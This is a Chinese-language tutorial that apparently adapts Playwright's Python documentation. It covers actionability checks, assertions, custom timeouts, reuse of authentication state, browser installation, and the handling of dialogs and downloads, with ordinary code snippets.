| 操作 | 可见 | 稳定 | 接收事件 | 可用 | 可编辑 |
| --- | --- | --- | --- | --- | --- |
| [locator.check()](https://playwright.net.cn/python/docs/api/class-locator#locator-check) | 是 | 是 | 是 | 是 | – |
| [locator.click()](https://playwright.net.cn/python/docs/api/class-locator#locator-click) | 是 | 是 | 是 | 是 | – |
| [locator.dblclick()](https://playwright.net.cn/python/docs/api/class-locator#locator-dblclick) | 是 | 是 | 是 | 是 | – |
| [locator.set_checked()](https://playwright.net.cn/python/docs/api/class-locator#locator-set-checked) | 是 | 是 | 是 | 是 | – |
| [locator.tap()](https://playwright.net.cn/python/docs/api/class-locator#locator-tap) | 是 | 是 | 是 | 是 | – |
| [locator.uncheck()](https://playwright.net.cn/python/docs/api/class-locator#locator-uncheck) | 是 | 是 | 是 | 是 | – |
| [locator.hover()](https://playwright.net.cn/python/docs/api/class-locator#locator-hover) | 是 | 是 | 是 | – | – |
| [locator.drag_to()](https://playwright.net.cn/python/docs/api/class-locator#locator-drag-to) | 是 | 是 | 是 | – | – |
| [locator.screenshot()](https://playwright.net.cn/python/docs/api/class-locator#locator-screenshot) | 是 | 是 | – | – | – |
| [locator.fill()](https://playwright.net.cn/python/docs/api/class-locator#locator-fill) | 是 | – | – | 是 | 是 |
| [locator.clear()](https://playwright.net.cn/python/docs/api/class-locator#locator-clear) | 是 | – | – | 是 | 是 |
| [locator.select_option()](https://playwright.net.cn/python/docs/api/class-locator#locator-select-option) | 是 | – | – | 是 | – |
| [locator.select_text()](https://playwright.net.cn/python/docs/api/class-locator#locator-select-text) | 是 | – | – | – | – |
| [locator.scroll_into_view_if_needed()](https://playwright.net.cn/python/docs/api/class-locator#locator-scroll-into-view-if-needed) | – | 是 | – | – | – |
| [locator.blur()](https://playwright.net.cn/python/docs/api/class-locator#locator-blur) | – | – | – | – | – |
| [locator.dispatch_event()](https://playwright.net.cn/python/docs/api/class-locator#locator-dispatch-event) | – | – | – | – | – |
| [locator.focus()](https://playwright.net.cn/python/docs/api/class-locator#locator-focus) | – | – | – | – | – |
| [locator.press()](https://playwright.net.cn/python/docs/api/class-locator#locator-press) | – | – | – | – | – |
| [locator.press_sequentially()](https://playwright.net.cn/python/docs/api/class-locator#locator-press-sequentially) | – | – | – | – | – |
| [locator.set_input_files()](https://playwright.net.cn/python/docs/api/class-locator#locator-set-input-files) | – | – | – | – | – |

某些操作（如 locator.click()）支持 `force` 选项，该选项会禁用非必要的操作可行性检查，例如，向 locator.click() 方法传递真值 (truthy) `force` 不会检查目标元素是否实际接收点击事件。

### 断言

Playwright 包含自动重试的断言，它们通过等待条件满足来消除不稳定性（flakiness），与操作前的自动等待类似。

| 断言 | 描述 |
| --- | --- |
| [expect(locator).to_be_attached()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-be-attached) | 元素已附加 |
| [expect(locator).to_be_checked()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-be-checked) | 复选框已选中 |
| [expect(locator).to_be_disabled()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-be-disabled) | 元素已禁用 |
| [expect(locator).to_be_editable()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-be-editable) | 元素可编辑 |
| [expect(locator).to_be_empty()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-be-empty) | 容器为空 |
| [expect(locator).to_be_enabled()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-be-enabled) | 元素可用 |
| [expect(locator).to_be_focused()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-be-focused) | 元素获得焦点 |
| [expect(locator).to_be_hidden()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-be-hidden) | 元素不可见 |
| [expect(locator).to_be_in_viewport()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-be-in-viewport) | 元素与视口相交 |
| [expect(locator).to_be_visible()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-be-visible) | 元素可见 |
| [expect(locator).to_contain_text()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-contain-text) | 元素包含文本 |
| [expect(locator).to_have_attribute()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-have-attribute) | 元素具有 DOM 属性 |
| [expect(locator).to_have_class()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-have-class) | 元素具有 class 属性 |
| [expect(locator).to_have_count()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-have-count) | 列表包含精确数量的子元素 |
| [expect(locator).to_have_css()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-have-css) | 元素具有 CSS 属性 |
| [expect(locator).to_have_id()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-have-id) | 元素具有 ID |
| [expect(locator).to_have_js_property()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-have-js-property) | 元素具有 JavaScript 属性 |
| [expect(locator).to_have_text()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-have-text) | 元素匹配文本 |
| [expect(locator).to_have_value()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-have-value) | 输入框有值 |
| [expect(locator).to_have_values()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-have-values) | select 元素有选中的选项 |
| [expect(page).to_have_title()](https://playwright.net.cn/python/docs/api/class-pageassertions#page-assertions-to-have-title) | 页面有标题 |
| [expect(page).to_have_url()](https://playwright.net.cn/python/docs/api/class-pageassertions#page-assertions-to-have-url) | 页面有 URL |
| [expect(response).to_be_ok()](https://playwright.net.cn/python/docs/api/class-apiresponseassertions#api-response-assertions-to-be-ok) | 响应状态为 OK |

### 可见

当元素具有非空的边框盒 (bounding box) 且没有计算样式 `visibility:hidden` 时，它被视为可见，因此根据此定义：

- 尺寸为零的元素**不**被视为可见。
- 具有 `display:none` 的元素**不**被视为可见。
- 具有 `opacity:0` 的元素**被**视为可见。

### 稳定[​](https://playwright.net.cn/python/docs/actionability#stable)

当元素在至少两个连续的动画帧中保持相同的边框盒 (bounding box) 时，它被视为稳定。

### 可用[​](https://playwright.net.cn/python/docs/actionability#enabled)

当元素**未被禁用**时，它被视为可用，当元素满足以下条件时，它**被禁用**：

- 它是带有 `[disabled]` 属性的 `<button>`、`<select>`、`<input>`、`<textarea>`、`<option>` 或 `<optgroup>`；
- 它是带有 `[disabled]` 属性的 `<fieldset>` 的一部分的 `<button>`、`<select>`、`<input>`、`<textarea>`、`<option>` 或 `<optgroup>`；
- 它是带有 `[aria-disabled=true]` 属性的元素的后代。

### 可编辑[​](https://playwright.net.cn/python/docs/actionability#editable)

当元素是可用且**不是只读**时，它被视为可编辑，当元素满足以下条件时，它**是只读的**：

- 它是带有 `[readonly]` 属性的 `<select>`、`<input>` 或 `<textarea>`；
- 它具有 `[aria-readonly=true]` 属性，并且其 aria role 支持此属性。

### 接收事件[​](https://playwright.net.cn/python/docs/actionability#receives-events)

当元素是操作点上指针事件的命中目标时，它被视为接收指针事件。例如，当点击点 `(10;10)` 时，Playwright 会检查是否有其他元素（通常是覆盖层）会捕获点 `(10;10)` 的点击。

比如在某个场景里，Playwright 会点击 `Sign Up` 按钮，而不管何时调用了 locator.click()

- 页面正在检查用户名是否唯一，并且 `Sign Up` 按钮被禁用；
- 与服务器检查后，被禁用的 `Sign Up` 按钮被替换为另一个现在可用的按钮。

## 断言

### 断言列表[​](https://playwright.net.cn/python/docs/test-assertions#list-of-assertions)

| 断言 | 描述 |
| --- | --- |
| [expect(locator).to_be_attached()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-be-attached) | 元素已附加 |
| [expect(locator).to_be_checked()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-be-checked) | 复选框已选中 |
| [expect(locator).to_be_disabled()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-be-disabled) | 元素已禁用 |
| [expect(locator).to_be_editable()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-be-editable) | 元素可编辑 |
| [expect(locator).to_be_empty()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-be-empty) | 容器为空 |
| [expect(locator).to_be_enabled()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-be-enabled) | 元素已启用 |
| [expect(locator).to_be_focused()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-be-focused) | 元素已获得焦点 |
| [expect(locator).to_be_hidden()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-be-hidden) | 元素不可见 |
| [expect(locator).to_be_in_viewport()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-be-in-viewport) | 元素与视口相交 |
| [expect(locator).to_be_visible()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-be-visible) | 元素可见 |
| [expect(locator).to_contain_text()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-contain-text) | 元素包含文本 |
| [expect(locator).to_have_accessible_description()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-have-accessible-description) | 元素具有匹配的[可访问描述](https://w3c.github.io/accname/#dfn-accessible-description) |
| [expect(locator).to_have_accessible_name()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-have-accessible-name) | 元素具有匹配的[可访问名称](https://w3c.github.io/accname/#dfn-accessible-name) |
| [expect(locator).to_have_attribute()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-have-attribute) | 元素具有 DOM 属性 |
| [expect(locator).to_have_class()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-have-class) | 元素具有 class 属性 |
| [expect(locator).to_have_count()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-have-count) | 列表具有准确数量的子元素 |
| [expect(locator).to_have_css()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-have-css) | 元素具有 CSS 属性 |
| [expect(locator).to_have_id()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-have-id) | 元素具有 ID |
| [expect(locator).to_have_js_property()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-have-js-property) | 元素具有 JavaScript 属性 |
| [expect(locator).to_have_role()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-have-role) | 元素具有特定的[ARIA 角色](https://www.w3.org/TR/wai-aria-1.2/#roles) |
| [expect(locator).to_have_text()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-have-text) | 元素匹配文本 |
| [expect(locator).to_have_value()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-have-value) | 输入框有值 |
| [expect(locator).to_have_values()](https://playwright.net.cn/python/docs/api/class-locatorassertions#locator-assertions-to-have-values) | Select 元素有选中的选项 |
| [expect(page).to_have_title()](https://playwright.net.cn/python/docs/api/class-pageassertions#page-assertions-to-have-title) | 页面有标题 |
| [expect(page).to_have_url()](https://playwright.net.cn/python/docs/api/class-pageassertions#page-assertions-to-have-url) | 页面有 URL |
| [expect(response).to_be_ok()](https://playwright.net.cn/python/docs/api/class-apiresponseassertions#api-response-assertions-to-be-ok) | 响应状态码为 OK |

### 自定义 Expect 消息

我们可以将自定义 expect 消息作为第二个参数传递给 `expect` 函数，例如

```
expect(page.get_by_text("Name"), "should be logged in").to_be_visible()
```

当 expect 失败时，错误将如下所示：

```
    def test_foobar(page: Page) -> None:
>       expect(page.get_by_text("Name"), "should be logged in").to_be_visible()
E       AssertionError: should be logged in
E       Actual value: None
E       Call log:
E       LocatorAssertions.to_be_visible with timeout 5000ms
E       waiting for get_by_text("Name")
E       waiting for get_by_text("Name")

tests/test_foobar.py:22: AssertionError
```

这行代码的含义是：“断言页面中包含文本 ‘Name’ 的元素是可见的；如果不可见，则提示错误信息 ‘should be logged in’。”

### 设置自定义超时

我们可以为断言设置全局或每个断言的自定义超时。默认超时时间是 5 秒

#### 全局超时

```
from playwright.sync_api import expect

expect.set_options(timeout=10_000)
```

#### 每个断言的超时

```
from playwright.sync_api import expect

def test_foobar(page: Page) -> None:
    expect(page.get_by_text("Name")).to_be_visible(timeout=10_000)
```

## 认证

Playwright 在称为浏览器上下文的隔离环境中执行测试。这种隔离模型提高了可重现性，并防止了级联测试失败。测试可以加载现有的认证状态。这消除了在每个测试中进行认证的需要，并加快了测试执行速度

Playwright 提供了一种在测试中重用已登录状态的方法。这样只需登录一次就可以跳过所有后续测试的登录步骤。Web 应用使用基于 Cookie 或基于 Token 的认证，认证状态通常存储在 Cookie 中，本地存储 (local storage) 中或 IndexedDB 中。Playwright 提供了 browser_context.storage_state() 方法，可用于从已认证的上下文检索存储状态，然后使用预填充的状态创建新的上下文。

```
# 将存储状态保存到文件中。
storage = context.storage_state(path="state.json")

# 使用保存的存储状态创建一个新的上下文。
context = browser.new_context(storage_state="state.json")
```

重用认证状态涵盖了基于 Cookie、本地存储 (local storage) 和 IndexedDB 的认证。极少数情况下，会话存储 (session storage) 被用于存储与登录状态相关的信息。会话存储特定于某个域，并且在页面加载之间不会持久化。Playwright 没有提供持久化会话存储的 API，但以下代码片段可用于保存/加载会话存储。

```
import os
# 获取会话存储并存储为环境变量
session_storage = page.evaluate("() => JSON.stringify(sessionStorage)")
os.environ["SESSION_STORAGE"] = session_storage

# 在新上下文中设置会话存储
session_storage = os.environ["SESSION_STORAGE"]
context.add_init_script("""(storage => {
  if (window.location.hostname === 'example.com') {
    const entries = JSON.parse(storage)
    for (const [key, value] of Object.entries(entries)) {
      window.sessionStorage.setItem(key, value)
    }
  }
})('""" + session_storage + "')")
```

## 浏览器

Playwright 可以安装受支持的浏览器。在不带参数的情况下运行此命令将安装默认浏览器。

```
playwright install
```

也可以通过提供参数来安装特定浏览器

```
playwright install webkit
```

使用 `playwright install --help` 可以查看所有支持的浏览器

Playwright 可以在 Chromium、WebKit 和 Firefox 浏览器以及品牌浏览器（如 Google Chrome 和 Microsoft Edge）上运行测试。它还可以在模拟的平板电脑和移动设备上运行

比如可以使用–device来指定模拟的手机：

```
pytest test_login.py --device="iPhone 13"
```

## 对话框

Playwright 可以与网页对话框进行交互，例如 `alert`、`confirm`、`prompt` 以及 `beforeunload` 确认框，默认情况下，playwright会关闭对话框，但我们可以在触发对话框的操作发生之前注册一个对话框处理程序，以选择 [dialog.accept()](https://playwright.net.cn/python/docs/api/class-dialog#dialog-accept) 或 [dialog.dismiss()](https://playwright.net.cn/python/docs/api/class-dialog#dialog-dismiss) 它

```
page.on("dialog", lambda dialog: dialog.accept())
page.get_by_role("button").click()
```

page.on(“dialog”) 监听器必须处理对话框，否则操作将会卡死。这是因为 Web 中的对话框是模态的，会阻塞页面进一步执行，直到它们被处理，比如下面这个代码就会卡死，而如果没有 page.on(“dialog”) 所有对话框都会被自动关闭。

```
page.on("dialog", lambda dialog: print(dialog.message))
page.get_by_role("button").click() # Will hang here
```

## 下载

```
# 开始等待下载
with page.expect_download() as download_info:
    # 执行启动下载的操作
    page.get_by_text("Download file").click()
download = download_info.value

# 等待下载过程完成并将下载的文件保存在某处
download.save_as("/path/to/save/at/" + download.suggested_filename)
```

如果不知道是什么触发了下载，仍然可以用下面的方式处理该事件：

```
page.on("download", lambda download: print(download.path()))
```
